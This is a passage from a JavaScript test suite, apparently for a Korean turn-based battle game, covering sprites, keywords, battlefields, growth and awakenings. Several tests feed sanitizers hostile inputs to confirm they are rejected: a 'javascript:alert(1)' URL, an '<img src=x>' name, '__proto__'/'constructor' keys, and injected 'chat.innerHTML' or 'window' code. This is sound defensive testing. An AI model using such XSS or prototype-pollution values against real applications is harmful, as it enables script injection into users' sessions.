  // setting off → no kit call
  calls.length = 0;
  await G.ensurePlayer(s, { ...deps, settings: () => ({ autoKit: false }) }, { force: true });
  assert.equal(calls.length, 1);
});

/* 74 */ await test('전투 무대: 일러는 시트에만 저장 · 아군은 좌우반전 · 공격자→피격자 카메라와 포즈', async () => {
  const PKU = await import(here + 'pkui.js');
  const art = { idle: '/user/images/BattleTale/a.webp', attack: '/user/images/BattleTale/b.webp', hit: 'javascript:alert(1)', facing: 'left' };
  const sh = C.normalizeSheet({ name: '레온', hp: 300, skills: ['사격: 물리 80'], sprites: art }, PROFILE, { side: 'ally' });
  assert.deepEqual(sh.sprites, { idle: art.idle, attack: art.attack, facing: 'left' }, 'unsafe sources are dropped');
  assert.equal(C.safeSprites({ attack: art.attack }), null, 'a standing picture is required');
  const me = hero(); me.sprites = sh.sprites;
  const foe = C.normalizeSheet({ name: '검은 코트', tier: 'C', hp: 9000, stats: { END: 10 }, skills: ['가만히: 강화'], sprites: art }, PROFILE, { side: 'enemy' });
  const b = E.createBattle({ party: [me], enemies: [foe], profile: PROFILE, seed: 'stage' });
  assert.ok(b.fighters.every(f => !f.sprites), 'stage art is not copied into the saved battle');
  const V = { allies: b.fighters.filter(f => f.side === 'ally').map(f => PKU.vf(f, { side: 'ally' })), foes: b.fighters.filter(f => f.side === 'enemy').map(f => PKU.vf(f, { side: 'enemy' })) };
  const ui = { cam: { actor: '검은 코트', targets: [{ name: V.allies[0].name, pose: 'hit' }], ko: [], color: '#fff' }, fx: { [V.allies[0].name]: [{ text: '-30', cls: 'dmg' }] } };
  const html = PKU.stageScene(V, { ui, art: () => sh.sprites, camMs: 1200 });
  assert.match(html, /class="stg cam2"/);
  const unit = name => html.split('<div class="su ').find(x => x.includes(`data-v="${name}"`)) ?? '';
  assert.match(unit(V.allies[0].name), /su-flip flip/, 'allies are mirrored');
  assert.doesNotMatch(unit('검은 코트'), /su-flip flip/, 'enemies keep the picture as drawn');
  assert.match(unit('검은 코트'), /p-atk/); assert.match(unit(V.allies[0].name), /p-hit/);
  assert.match(unit('검은 코트'), /su-img attack/);
  assert.doesNotMatch(html, /javascript:/);
  // without art: portrait or emblem, no camera when nothing is playing
  const plain = PKU.stageScene(V, { ui: {} });
  assert.doesNotMatch(plain, /cam[12]/); assert.match(plain, /su-card/);
});

/* 75 */ await test('키트를 시트와 한 번에: 시트 호출이 코드까지 쓰면 추가 호출 없음 · 틀린 조각만 한 번 고침', async () => {
  const mk = kit => {
    const calls = [];
    const deps = {
      persona: () => ({ name: '카인', text: '보라 검기를 쓰는 검사.' }), statFields: () => null, statedRank: () => '',
      auxReady: () => true, toast: () => {}, trace: () => {}, lore: async () => '', settings: () => ({}), cache: { set: () => {} },
      auxJson: async msgs => {
        const text = msgs.map(m => m.content).join('\n');
        calls.push(text);
        if (/combat kit/.test(text)) return { passive: { name: '잔영', desc: 'x', code: "if (ctx.hook === 'beforeAttack') fx.dmgMul(1.1, '잔영');" }, skills: [{ skill: '보라 베기', name: '검흔', code: "if (ctx.hook === 'onUse') fx.flag('mark', 1);" }] };
        return { tier: 'C', kit, stats: { STR: 60 }, skills: ['보라 베기: 물리 70', '그림자 찌르기: 물리 60'] };
      },
    };
    return { calls, deps };
  };
  const good = { passive: { name: '잔영', desc: '베기마다 잔영이 남는다', code: "if (ctx.hook === 'afterAttack') fx.flag('echo', (ctx.mem.echo || 0) + 1);" }, skills: [{ skill: '보라 베기', name: '검흔', desc: 'x', code: "if (ctx.hook === 'onUse') fx.flag('mark', 1);" }] };
  let t = mk(good);
  let s = G.stateOf({}); s.profile = PROFILE;
  let sh = await G.ensurePlayer(s, t.deps, { force: true });
  assert.equal(t.calls.length, 1, 'the sheet call already carries the code');
  assert.match(t.calls[0], /Coded kit — design it WITH the sheet/);
  assert.equal(sh.customPassive?.name, '잔영');
  assert.equal(sh.skills.find(k => k.name === '보라 베기')?.customFx?.name, '검흔');
  // a broken skill piece: the passive is kept, one fixing call fills the skill
  t = mk({ ...good, skills: [{ skill: '보라 베기', name: '나쁨', code: "chat.innerHTML = 1" }] });
  s = G.stateOf({}); s.profile = PROFILE;
  sh = await G.ensurePlayer(s, t.deps, { force: true });
  assert.equal(t.calls.length, 2);
  assert.match(t.calls[1], /Previous attempt failed/);
  assert.equal(sh.customPassive?.desc, '베기마다 잔영이 남는다', 'the passive from the sheet call is kept');
  assert.equal(sh.skills.find(k => k.name === '보라 베기')?.customFx?.name, '검흔');
});

const KWX = await import(here + 'keywords.js');
const kwProfile = kws => C.normalizeProfile({ ...PROFILE, keywords: kws });
const kwBattle = (defs, mine, theirs = ['가만히: 강화']) => {
  const p = kwProfile(defs);
  const me = hero(); me.skills = mine.map(k => C.normalizeSkill({ acc: 100, cost: 0, ...k }, { maxSp: 200 }));
  const foe = C.normalizeSheet({ name: '과녁', tier: 'C', hp: 9000, threat: 'elite', stats: { END: 50 }, skills: theirs }, p, { side: 'enemy' });
  const b = E.createBattle({ party: [me], enemies: [foe], profile: p, seed: 'kw' });
  const foeOf = x => x.fighters.find(f => f.side === 'enemy'), meOf = x => x.fighters.find(f => f.isPlayer);
  const use = (x, skill) => E.resolveTurn(x, [{ actor: 'player', type: 'skill', skill, target: foeOf(x).id }]);
  return { b, foeOf, meOf, use };
};

/* 76 */ await test('공용 키워드: 쌓기 → 가득 차면 터짐 · 소비는 위력으로 · 전투마다 같은 결과', () => {
  const full = kwBattle([{ name: '잔상', holder: 'target', max: 3, at: 'full', burst: 'damage', amount: 10 }], [{ name: '베기', kind: 'physical', power: 20, kw: { name: '잔상', role: 'gain', n: 2 } }]);
  let r = full.use(full.b, '베기');
  assert.equal(E.kwCount(full.foeOf(r.battle), '잔상'), 2);
  const again = full.use(full.b, '베기');
  assert.deepEqual(again.events, r.events, 'same input, same result');
  r = full.use(r.battle, '베기');
  assert.ok(r.events.some(e => e.t === 'kwburst' && e.name === '잔상' && e.n === 3), 'goes off when full');
  assert.equal(E.kwCount(full.foeOf(r.battle), '잔상'), 0);
  const spend = kwBattle([{ name: '균열', holder: 'target', max: 4, at: 'spend', burst: 'none' }], [{ name: '금', kind: 'physical', power: 10, kw: '균열:생성3' }, { name: '결정타', kind: 'physical', power: 80, kw: '균열:소비(위력)' }]);
  r = spend.use(spend.b, '금');
  const sk = spend.meOf(r.battle).skills[1], foe = spend.foeOf(r.battle);
  const boosted = E.rawDamage(r.battle, spend.meOf(r.battle), foe, sk, { rand: 1 });
  const plainFoe = { ...foe, kw: {} };
  assert.ok(boosted > E.rawDamage(r.battle, spend.meOf(r.battle), plainFoe, sk, { rand: 1 }) * 1.4);
  r = spend.use(r.battle, '결정타');
  assert.ok(r.events.some(e => e.t === 'kwspend' && e.n === 3));
  assert.equal(E.kwCount(spend.foeOf(r.battle), '균열'), 0);
});

/* 77 */ await test('공용 키워드: 상대가 쌓은 것 되받기 · 자동 쌓기는 턴당 한 번 · 편집기 왕복 · 위험한 이름 차단', () => {
  const st = kwBattle([{ name: '균열', holder: 'target', max: 4, at: 'spend', burst: 'none' }], [{ name: '되받기', kind: 'buff', target: 'self', kw: { name: '균열', role: 'spend', effect: 'heal', from: 'self' } }]);
  const me = st.meOf(st.b); me.kw = { 균열: 3 }; me.hp = 200;
  const r = st.use(st.b, '되받기');
  assert.ok(r.events.some(e => e.t === 'kwspend' && e.steal), 'spending what the foe put on me');
  assert.ok(r.events.some(e => e.t === 'heal' && e.who === me.name));
  const auto = kwBattle([{ name: '투지', holder: 'self', on: 'hit', max: 6, at: 'spend' }], [{ name: '연타', kind: 'physical', power: 10, hits: 3, kw: { name: '투지', role: 'spend', effect: 'haste' } }, { name: '찌르기', kind: 'physical', power: 10, hits: 3 }]);
  const r2 = auto.use(auto.b, '찌르기');
  assert.equal(E.kwCount(auto.meOf(r2.battle), '투지'), 1, 'a 3-hit move builds it once a turn');
  for (const kw of ['균열:생성2', '균열:소비(회복)', '균열:소비(위력)@나', '균열:증폭1']) {
    const k = C.normalizeSkill({ name: '가나', kind: 'physical', power: 60, kw });
    assert.deepEqual(C.normalizeSkill(C.skillLine(k)).kw, k.kw, kw);
  }
  assert.equal(KWX.normalizeKeywords([{ name: 'constructor' }, { name: '__proto__' }, { name: '<b>' }]).map(k => k.name).join(), 'b');
  assert.equal(C.setTypeSystem(kwProfile([{ name: '균열' }]), 'pokemon').keywords.length, 1, 'kept across rule switches');
});

/* 78 */ await test('공용 키워드: 키트는 쌓는 기술과 쓰는 기술을 함께 갖는다 · AI가 정한 역할은 유지', () => {
  const p = kwProfile(KWX.DEFAULT_KEYWORDS);
  for (let i = 0; i < 30; i++) {
    const sh = C.normalizeSheet({ name: `인물${i}`, tier: 'C', archetype: ['burst', 'tank', 'combo', 'support', 'trickster'][i % 5], skills: ['베기: 물리 50', '강타: 물리 90', '집중: 강화 자신 공격+1', '흔들기: 약화 대상 방어-1', '불꽃: 마법 70 화염'].slice(0, 2 + i % 4) }, p, { side: 'enemy' });
    C.auditSheet(sh, p, {});
    for (const d of p.keywords) {
      const mine = sh.skills.filter(k => k.kw?.key === d.name);
      if (!mine.length) continue;
      assert.ok(d.on !== 'skill' || mine.some(k => k.kw.role === 'gain'), `${sh.name} ${d.name} must build`);
      assert.ok(d.at === 'full' || mine.some(k => k.kw.role === 'spend'), `${sh.name} ${d.name} must spend`);
    }
    assert.ok(sh.skills.some(k => k.kw), `${sh.name} uses a keyword`);
    const once = JSON.stringify(sh.skills); KWX.fitKeywords(sh, p.keywords);
    assert.equal(JSON.stringify(sh.skills), once, 'fitting twice changes nothing');
  }
  const own = C.normalizeSheet({ name: '직접', tier: 'C', skills: [{ name: '가', kind: 'physical', power: 90, kw: '균열:생성2' }, { name: '나', kind: 'physical', power: 40, kw: '균열:소비(기력)' }] }, p, {});
  KWX.fitKeywords(own, p.keywords);
  assert.equal(KWX.kwToken(own.skills[0].kw), '균열:생성2'); assert.equal(KWX.kwToken(own.skills[1].kw), '균열:소비(기력)');
});

/* 79 */ await test('공용 키워드 만들기: 코드는 보안 검사와 모의전을 거치고, 나쁜 것은 빠지고, 모자라면 기본으로 채운다', async () => {
  const calls = [];
  const s = G.stateOf({}); s.profile = PROFILE;
  const d = { ...deps, auxReady: () => true, settings: () => ({}), auxJson: async m => { calls.push(m[1].content); return calls.length === 1
    ? { keywords: [{ name: '전류', holder: 'target', on: 'hit', max: 4, code: "if (ctx.hook === 'onBurst') { fx.hurt(ctx.spent * 2, '방전'); }" }, { name: '나쁨', holder: 'target', code: 'chat.innerHTML = 1' }, { name: '투지', holder: 'self', on: 'hurt', max: 4, at: 'spend', burst: 'heal', amount: 8 }] }
    : { keywords: [] }; } };
  const list = await G.makeKeywords(s, d);
  assert.equal(calls.length, 2); assert.match(calls[1], /나쁨/);
  assert.ok(list.find(k => k.name === '전류')?.code); assert.ok(!list.some(k => k.name === '나쁨'));
  assert.ok(list.length >= 3 && s.profile.keywords === list);
  s.battle = { status: 'active' };
  await assert.rejects(G.makeKeywords(s, d), /전투가 끝난/);
});

/* 80 */ await test('행적: 전투마다 한 번만 기록되고 다시 하기를 누르면 사라진다', () => {
  const s = freshParty('deed');
  const foe = s.battle.st.fighters.find(f => f.side === 'enemy'); foe.hp = 1; foe.statuses = [];
  const key = 'local:1';
  let guard = 0;
  while (s.battle.status === 'active' && guard++ < 6) {
    const r = E.resolveTurn(s.battle.st, [{ actor: 'player', type: 'skill', skill: '섬광 베기', target: foe.id }]);
    s.battle.st = r.battle; s.battle.status = r.battle.status; s.battle.turn = r.battle.turn;
    s.battle.history.push({ key: key + guard, turn: guard, events: r.events });
  }
  assert.equal(s.battle.status, 'win');
  G.finishBattle(s, SET); G.finishBattle(s, SET);
  assert.equal(s.deeds.length, 1);
  assert.ok(G.retryBattle(s, SET));
  assert.equal(s.deeds.length, 0);
  const dd = KWX.deedsOf({ status: 'win', name: '나', history: [{ events: [{ t: 'use', who: '나', skill: 'a' }, { t: 'hit', who: '적', target: '나', to: 12 }, { t: 'kwspend', who: '나', name: '균열', steal: true }] }] });
  assert.deepEqual(dd.marks, { comeback: 1, spend: 1, steal: 1 });
});

const FLD = await import(here + 'field.js');
const fieldBattle = (field, { foeHp = 4000, mine } = {}) => {
  const me = hero(); if (mine) me.skills = mine.map(k => C.normalizeSkill({ acc: 100, cost: 0, ...k }, { maxSp: 200 }));
  const foe = C.normalizeSheet({ name: '맞수', tier: 'C', threat: 'elite', hp: foeHp, stats: { STR: 5, AGI: 5, END: 50 }, skills: ['가만히: 강화'] }, PROFILE, { side: 'enemy' });
  const b = E.createBattle({ party: [me], enemies: [foe], profile: PROFILE, seed: 'fld', field, format: 'singles' });
  return { b, me: x => x.fighters.find(f => f.isPlayer), foe: x => x.fighters.find(f => f.side === 'enemy') };
};

/* 81 */ await test('전장: 흐름이 턴마다 바뀌고 위력에 반영 · 물건은 한 번 · 자리는 먼저 잡은 쪽', () => {
  const raw = { desc: '홀', tides: [{ name: '가', up: 'light', down: 'heavy' }, { name: '나', up: 'heavy', down: 'light' }], things: [{ kind: 'object', name: '샹들리에', effect: 'damage', amount: 12 }, { kind: 'spot', name: '계단 위' }] };
  const t = fieldBattle(raw, { mine: [{ name: '견제', kind: 'physical', power: 40 }, { name: '강타', kind: 'physical', power: 90 }] });
  const dmg = (b, i) => E.rawDamage(b, t.me(b), t.foe(b), t.me(b).skills[i], { rand: 1 });
  const plain = { ...t.b, field: null };
  assert.ok(Math.abs(dmg(t.b, 0) / dmg(plain, 0) - 1.3) < 0.01); assert.ok(Math.abs(dmg(t.b, 1) / dmg(plain, 1) - 0.85) < 0.01);
  assert.ok(Math.abs(dmg({ ...t.b, turn: 2 }, 1) / dmg(plain, 1) - 1.3) < 0.01, 'the next turn favours the other');
  let r = E.resolveTurn(t.b, [{ actor: 'player', type: 'field', thing: '샹들리에' }]);
  if (r.events.some(e => e.t === 'fielduse' && e.who === '한결')) assert.ok(r.events.some(e => e.t === 'hit' && e.label === '샹들리에'));
  const r2 = E.resolveTurn(r.battle, [{ actor: 'player', type: 'field', thing: '샹들리에' }]);
  assert.ok(r2.events.some(e => e.t === 'fieldlate' && e.who === '한결') && r2.events.some(e => e.t === 'use' && e.who === '한결'), 'too late still attacks');
  const s = fieldBattle({ ...raw, tides: [] });
  s.b.field.things[1].owner = s.me(s.b).id;
  assert.ok(E.fieldMul(s.b, s.me(s.b), s.foe(s.b), { power: 50 }) > 1.15); assert.ok(E.fieldMul(s.b, s.foe(s.b), s.me(s.b), { power: 50 }) < 0.85);
  assert.equal(FLD.thingBlocked(s.b, s.foe(s.b), s.b.field.things[1]), '한결이(가) 차지');
});

/* 82 */ await test('전장: 위험은 예고되고, 방어하면 피하고, 전장이 마무리하지 않으며, 다음 국면으로 바뀐다 · 같은 입력 같은 결과', () => {
  const raw = { desc: '홀', tides: [{ name: '가', up: 'light' }], things: [{ kind: 'object', name: '돌', effect: 'heal' }], timer: { name: '붕괴', turns: 2, amount: 20 }, next: { desc: '잔해', things: [{ kind: 'object', name: '파편', effect: 'bleed' }], tides: [] } };
  const t = fieldBattle(raw);
  t.foe(t.b).hp = 3; t.foe(t.b).threat = 'minion';
  let r = E.resolveTurn(t.b, [{ actor: 'player', type: 'rest' }]);
  assert.ok(r.events.some(e => e.t === 'timer' && e.left === 1));
  const r2 = E.resolveTurn(r.battle, [{ actor: 'player', type: 'defend' }]);
  assert.ok(r2.events.some(e => e.t === 'blastsafe' && e.who === '한결'));
  assert.ok(!t.foe(r2.battle).down, 'the field never finishes anyone');
  assert.ok(r2.events.some(e => e.t === 'shift') && r2.battle.field.things[0].name === '파편' && !r2.battle.field.timer);
  assert.deepEqual(E.resolveTurn(r.battle, [{ actor: 'player', type: 'defend' }]).events, r2.events);
  const bad = FLD.normalizeField({ things: [{ name: '<img src=x>', kind: 'object', effect: 'constructor', amount: 999 }], tides: [{ name: 'x', up: '__proto__' }] });
  assert.ok(!/[<>]/.test(JSON.stringify(bad))); assert.equal(bad.things[0].effect, 'damage'); assert.equal(bad.things[0].amount, 14);
});

/* 83 */ await test('전장: 무적 배율이면 피해 없음 · 키워드와 반응 · 패널과 글 명령 · 끄기', async () => {
  const raw = { desc: '홀', things: [{ kind: 'object', name: '기름통', effect: 'damage', amount: 10, react: '균열' }], tides: [] };
  const p = C.normalizeProfile({ ...PROFILE, keywords: [{ name: '균열', holder: 'target', max: 4 }] });
  const mk = opt => { const me = hero(); const foe = C.normalizeSheet({ name: '맞수', tier: 'C', hp: 4000, stats: { END: 50, AGI: 1 }, skills: ['가만히: 강화'] }, p, { side: 'enemy' }); const b = E.createBattle({ party: [me], enemies: [foe], profile: p, seed: 'rx', field: raw, format: 'singles', ...opt }); const f = b.fighters.find(x => x.side === 'enemy'); f.kw = { 균열: 3 }; b.intents = { [f.id]: { type: 'defend' } }; return b; };
  const b = mk({});
  const f = b.fighters.find(x => x.side === 'enemy'); b.intents[f.id] = { type: 'wait' };
  const r = E.resolveTurn(b, [{ actor: 'player', type: 'field', thing: '기름통' }]);
  assert.ok(r.events.some(e => e.t === 'react' && e.n === 3)); assert.equal(E.kwCount(r.battle.fighters.find(x => x.side === 'enemy'), '균열'), 0);
  const inv = mk({ takeMul: 0 });
  inv.intents[inv.fighters.find(x => x.side === 'enemy').id] = { type: 'field', thing: '기름통' };
  const ri = E.resolveTurn(inv, [{ actor: 'player', type: 'rest' }]);
  assert.equal(ri.battle.fighters.find(x => x.isPlayer).hp, inv.fighters.find(x => x.isPlayer).hp);
  for (const m of ['party', 'duel']) {
    const M = (await import(here + `modes/${m}.js`)).default;
    const st = M.create({ spec: { place: '저택 연회장' }, profile: p, party: [hero()], allies: [], enemies: [C.normalizeSheet({ name: '맞수', tier: 'C', skills: ['a: 물리 40'] }, p, { side: 'enemy' })], seed: 'm', settings: {} });
    assert.ok(st.field.things.some(t => t.name === '샹들리에'), 'a place without its own field gets one');
    const act = M.onAct('m:field', '샹들리에', st, { ui: {}, value: () => '' });
    assert.equal(M.quick(act.body, st).thing, '샹들리에');
    assert.equal(M.local('샹들리에를 끊어 떨어뜨린다', st)[0].type, 'field');
    assert.ok(M.menu(st, 'field', { ui: {}, inventory: [] }).some(i => i.act === 'm:field'));
    assert.match(M.status(st, p, { lang: 'en' }), /Battlefield/);
    assert.equal(M.create({ spec: {}, profile: p, party: [hero()], allies: [], enemies: [hero()], seed: 'm', settings: { battlefield: false } }).field, null);
  }
});

/* 84 */ await test('전투 장면: 막혀서 못 닿은 줄은 앞사람이 아니라 그 행동을 한 사람의 장면에 붙는다', async () => {
  const U = await import(here + 'ui.js');
  const { steps } = U.buildSteps([{ t: 'turn', n: 1 }, { t: 'use', who: '적', skill: 'a', kind: 'buff' }, { t: 'blocked', who: '나', target: '적' }, { t: 'use', who: '나', skill: 'b', kind: 'physical' }], { 나: { hp: 1, maxHp: 1 }, 적: { hp: 1, maxHp: 1 } }, { showRolls: false });
  assert.deepEqual(steps.map(s => s.events.map(e => e.t).join()), ['use', 'blocked,use']);
});

const GR = await import(here + 'growth.js');
const growState = (sheet = {}) => { const s = G.stateOf({}); s.profile = C.normalizeProfile({ ...PROFILE, keywords: KWX.DEFAULT_KEYWORDS }); s.player = { ...C.normalizeSheet({ name: '한결', tier: 'C', hp: 600, sp: 120, stats: { STR: 60, INT: 45, AGI: 50, END: 50, SEN: 45, LUK: 45 }, skills: ['섬광 베기: 물리 60', '강타: 물리 80', '집중: 강화 자신 공격+1'], ...sheet }, s.profile, { side: 'ally' }), id: 'player', isPlayer: true }; KWX.fitKeywords(s.player, s.profile.keywords); return s; };
const won = (s, id = 'b1', marks = { comeback: 1 }) => GR.bookBattle(s, s.profile, { id, xp: 60, marks, big: true });

/* 85 */ await test('성장: 큰 전투만 크게 · 전투당 한 번 · 포인트는 등급 상한까지 · 상한이면 깨달음으로', () => {
  assert.ok(GR.battleXp({ enemies: Array(8).fill({ threat: 'minion' }), status: 'win' }) <= 12);
  assert.equal(GR.battleXp({ enemies: [{ threat: 'elite' }], status: 'lose' }), 15);
  assert.equal(GR.battleXp({ enemies: [{ threat: 'normal', codexId: 'x' }], status: 'win' }), 30);
  const s = growState();
  assert.equal(won(s).levels, 1); assert.equal(won(s), null, 'the same battle twice');
  const g = GR.growthOf(s);
  assert.equal(g.points, 2);
  assert.ok(GR.raiseOne(s, s.profile, 'STR') > 0); assert.ok(s.player.stats.STR <= 70);
  s.player.stats.STR = 70; assert.equal(GR.raiseOne(s, s.profile, 'STR'), 0, 'rank cap'); assert.equal(g.points, 1);
  assert.equal(GR.raiseOne(s, s.profile, '__proto__'), 0);
  for (const k of Object.keys(s.player.stats)) s.player.stats[k] = 70; s.player.maxHp = 800; s.player.maxSp = 200;
  const got = won(s, 'b2', {}); assert.ok(got.xpToInsight && got.insight === 2);
});

/* 86 */ await test('각성: 후보 정리 · 종류별 적용 · 등급 예산 · 나쁜 값 차단 · 되돌리기', async () => {
  const s = growState(); GR.growthOf(s).insight = 20;
  const spend = s.player.skills.find(k => k.kw?.role === 'spend'), kw = spend.kw.key;
  assert.equal(GR.normalizeAwakening({ name: 'x', type: 'constructor' }), null);
  assert.equal(GR.normalizeAwakening({ name: 'x', type: 'trait', gain: { dmg: 999 } }).gain.dmg, 8, 'always-on stays small');
  assert.ok(!/[<>]/.test(GR.normalizeAwakening({ name: '<b>', type: 'trait', gain: { dmg: 3 }, desc: '<img>' }).desc));
  assert.equal(GR.applyAwakening(s.player, GR.normalizeAwakening({ name: 'a', type: 'skill', skill: '없음', change: { power: 5 } }), s.profile), null);
  assert.equal(GR.applyAwakening(s.player, GR.normalizeAwakening({ name: 'a', type: 'kw', kw: '없음', set: { max: 5 } }), s.profile), null);
  const learned = GR.applyAwakening(s.player, GR.normalizeAwakening({ name: '배움', type: 'learn', line: '천지개벽: 물리 300' }), s.profile);
  assert.ok(learned.skills.at(-1).power <= 140, 'rank budget');
  const calls = [];
  const d = { ...deps, auxReady: () => true, settings: () => ({}), auxJson: async m => { calls.push(m[1].content); return calls.length === 1 ? { offers: [
    { name: '깊은 상처', type: 'kw', kw, set: { max: 6 } }, { name: '엉터리', type: 'skill', skill: '없음', change: { power: 5 } }, { name: '잔영', type: 'code', idea: '공격이 맞을 때마다' }] }
    : { name: '잔영', desc: 'd', code: calls.length === 2 ? 'chat.x = 1' : "if (ctx.hook === 'afterAttack') fx.sp(1);" }; } };
  const offers = await G.offerAwakening(s, d);
  assert.equal(offers.length, 3); assert.ok(!offers.some(o => o.name === '엉터리')); assert.match(calls[0], new RegExp(kw));
  const before = JSON.stringify(s.player);
  const i = offers.findIndex(o => o.type === 'code');
  await G.takeAwakening(s, d, i);
  assert.equal(calls.length, 3, 'coded only when chosen, fixed once'); assert.ok(s.player.awakenings[0].code);
  assert.equal(GR.growthOf(s).insight, 20 - 9);
  assert.ok(G.undoAwakening(s)); assert.equal(JSON.stringify(s.player), before); assert.equal(GR.growthOf(s).insight, 20);
  const bad = { ...d, auxJson: async () => ({ code: 'window.x' }) };
  await assert.rejects(G.takeAwakening(s, bad, i)); assert.equal(GR.growthOf(s).insight, 20, 'a failure costs nothing'); assert.equal(JSON.stringify(s.player), before);
  await G.takeAwakening(s, d, offers.findIndex(o => o.type === 'kw'));
  assert.equal(C.normalizeSheet(JSON.parse(JSON.stringify(s.player)), s.profile, {}).awakenings.length, 1, 'kept on the sheet');
  s.battle = { status: 'active' }; await assert.rejects(G.offerAwakening(s, d)); s.battle = null;
  GR.growthOf(s).insight = 50;
  assert.equal((await G.offerAwakening(s, { ...deps })).length, 3, 'without an aux model the deeds make the offers');
});

/* 87 */ await test('각성이 전투에서 작동: 특성 피해와 대가 · 나만의 키워드 · 사건 특성은 턴당 한 번', () => {
  const defs = [{ name: '잔상', holder: 'target', max: 3, at: 'full', burst: 'damage' }];
  const t = kwBattle(defs, [{ name: '베기', kind: 'physical', power: 40, hits: 3, kw: '잔상:생성3' }]);
  const me = t.meOf(t.b), foe = t.foeOf(t.b);
  const base = E.rawDamage(t.b, me, foe, me.skills[0], { rand: 1 });
  me.awakenings = GR.normalizeAwakenings([{ name: 'a', type: 'trait', when: 'lowHp', gain: { dmg: 20 }, cost: { take: 10 } }]);
  assert.equal(E.rawDamage(t.b, me, foe, me.skills[0], { rand: 1 }), base);
  me.hp = 10; assert.ok(Math.abs(E.rawDamage(t.b, me, foe, me.skills[0], { rand: 1 }) / base - 1.2) < 0.01);
  me.hp = 600; assert.ok(Math.abs(E.traitMul(t.b, foe, me, {}) - 1.1) < 0.001, 'the price is always paid');
  me.awakenings = GR.normalizeAwakenings(Array.from({ length: 8 }, (_, i) => ({ name: `z${i}`, type: 'trait', when: 'opening', gain: { dmg: 25 } })));
  assert.ok(E.traitMul(t.b, me, foe, {}) <= 1.4 + 1e-9, 'stacking is capped');
  me.awakenings = GR.normalizeAwakenings([{ name: 'k', type: 'kw', kw: '잔상', set: { max: 6 } }]);
  const r = t.use(t.b, '베기');
  assert.ok(!r.events.some(e => e.t === 'kwburst') && E.kwCount(t.foeOf(r.battle), '잔상') === 3, 'their own limit is 6');
  const u = kwBattle(defs, [{ name: '베기', kind: 'physical', power: 10 }]);
  const f = u.foeOf(u.b); f.skills = [C.normalizeSkill({ name: '연타', kind: 'physical', power: 10, hits: 4, acc: 100 })]; u.b.intents = { [f.id]: { type: 'skill', skill: '연타', target: 'player' } };
  const m2 = u.meOf(u.b); m2.sp = 10; m2.awakenings = GR.normalizeAwakenings([{ name: '버팀', type: 'trait', on: 'hurt', gain: { sp: 5 } }]);
  const r2 = u.use(u.b, '베기');
  assert.equal(r2.events.filter(e => e.t === 'awaken').length, 1);
});

/* 88 */ await test('성장은 다시 하기와 함께 되돌아가고, 처음부터 다시 만든 시트에는 쓴 포인트가 돌아온다', async () => {
  const s = freshParty('grow'); const set = { ...SET };
  const foe = s.battle.st.fighters.find(f => f.side === 'enemy'); foe.threat = 'boss';
  s.battle.status = s.battle.st.status = 'win';
  G.finishBattle(s, set); G.finishBattle(s, set);
  assert.ok(s.battle.gained === null || s.growth.level >= 1); const xp = s.growth.xp + s.growth.level * 1000;
  assert.ok(xp > 1000); assert.equal(Object.keys(s.growth.log).length, 1);
  s.battle.resultPending = true; assert.ok(G.retryBattle(s, set)); assert.ok(!s.growth || (GR.growthOf(s).xp === 0 && GR.growthOf(s).level === 1));
  const off = freshParty('grow2'); off.battle.status = off.battle.st.status = 'win'; G.finishBattle(off, { ...SET, battleGrowth: false }); assert.ok(!off.battle.gained);
  const z = growState(); won(z); GR.raiseOne(z, z.profile, 'STR'); assert.equal(GR.growthOf(z).points, 1);
  z.player.awakenings = GR.normalizeAwakenings([{ name: 'a', type: 'trait', gain: { dmg: 5 } }]);
  await G.ensurePlayer(z, { ...deps, persona: () => ({ name: '한결', text: '검사' }) }, { force: true });
  assert.equal(GR.growthOf(z).points, 2); assert.equal(z.player.awakenings.length, 1, 'awakenings survive a rebuild');
});

/* 89 */ await test('도감 캐릭터에는 보스·라이벌·동료 같은 고정 역할이 없다 (예전에 저장된 것도)', () => {
  const s = G.stateOf({}); s.profile = PROFILE;
  const book = {}; const d = { ...deps, codex: G.codexBook(() => book) };
  const e = G.registerCharacter(s, d, { name: '모르간', tier: 'C', role: 'boss', threat: 'boss', stats: { STR: 60 }, skills: ['베기: 물리 60'] }, { side: 'enemy' });
  assert.equal(e.sheet.threat, 'normal'); assert.ok(e.sheet.maxHp <= 800, 'no boss HP');
  const old = { ...e.sheet, threat: 'boss', codexId: e.id };
  const b = E.createBattle({ party: [hero()], enemies: [old, C.normalizeSheet({ name: '거대 괴수', tier: 'C', threat: 'boss', skills: ['물기: 물리 60'] }, PROFILE, { side: 'enemy' })], profile: PROFILE, seed: 'role' });
  assert.equal(b.fighters.find(f => f.name === '모르간').threat, 'normal');
  assert.equal(b.fighters.find(f => f.name === '거대 괴수').threat, 'boss', 'an unnamed monster may still be one');
});

for (const [mark, name, err] of results) console.log(`${mark} ${name}${err ? `\n    ${err}` : ''}`);
const failed = results.filter(r => r[0] === '✖').length;
console.log(failed ? `\n${failed}개 실패` : `\n전부 통과 (${results.length}개)`);
process.exit(failed ? 1 : 0);
